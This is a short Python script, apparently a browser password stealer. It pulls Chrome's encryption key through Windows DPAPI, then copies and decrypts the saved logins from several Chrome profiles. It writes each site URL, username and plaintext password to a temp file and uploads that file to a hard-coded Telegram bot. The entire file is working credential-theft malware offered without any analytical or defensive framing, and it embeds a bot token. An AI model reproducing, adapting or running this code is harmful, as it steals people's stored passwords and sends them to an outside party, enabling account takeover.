import os, json, base64, sqlite3, shutil, tempfile, requests
import win32crypt
from Crypto.Cipher import AES

TOKEN = "9139137219:AAGbYoH048TAS7kdwTBnDaOSGBJFXjGQkow"
CHAT_ID = "6967502281"

def get_key(state_path):
    with open(state_path, "r", encoding="utf-8") as f:
        ls = json.load(f)
    enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:]
    return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]

def dec(enc, key):
    try:
        iv, payload = enc[3:15], enc[15:]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload)[:-16].decode("utf-8", errors="ignore")
    except Exception:
        return "<fail>"

def grab_passwords():
    local = os.environ["LOCALAPPDATA"]
    state = os.path.join(local, "Google", "Chrome", "User Data", "Local State")
    if not os.path.exists(state):
        return "Chrome not found"
    key = get_key(state)
    out = []
    for prof in ["Default", "Profile 1", "Profile 2"]:
        db = os.path.join(local, "Google", "Chrome", "User Data", prof, "Login Data")
        if not os.path.exists(db):
            continue
        tmp = os.path.join(tempfile.gettempdir(), f"_{prof}.db")
        shutil.copy2(db, tmp)
        con = sqlite3.connect(tmp)
        cur = con.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc in cur.fetchall():
            if enc:
                out.append(f"{url} | {user} | {dec(enc, key)}")
        con.close()
        os.remove(tmp)
    return "\n".join(out)

def send_file(path, name):
    try:
        with open(path, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", 
                          data={"chat_id": CHAT_ID}, files={"document": (name, f)}, timeout=60)
    except Exception:
        pass

def main():
    data = grab_passwords()
    p = os.path.join(tempfile.gettempdir(), "pass.txt")
    open(p, "w", encoding="utf-8").write(data)
    send_file(p, "passwords.txt")

if __name__ == "__main__":
    main()
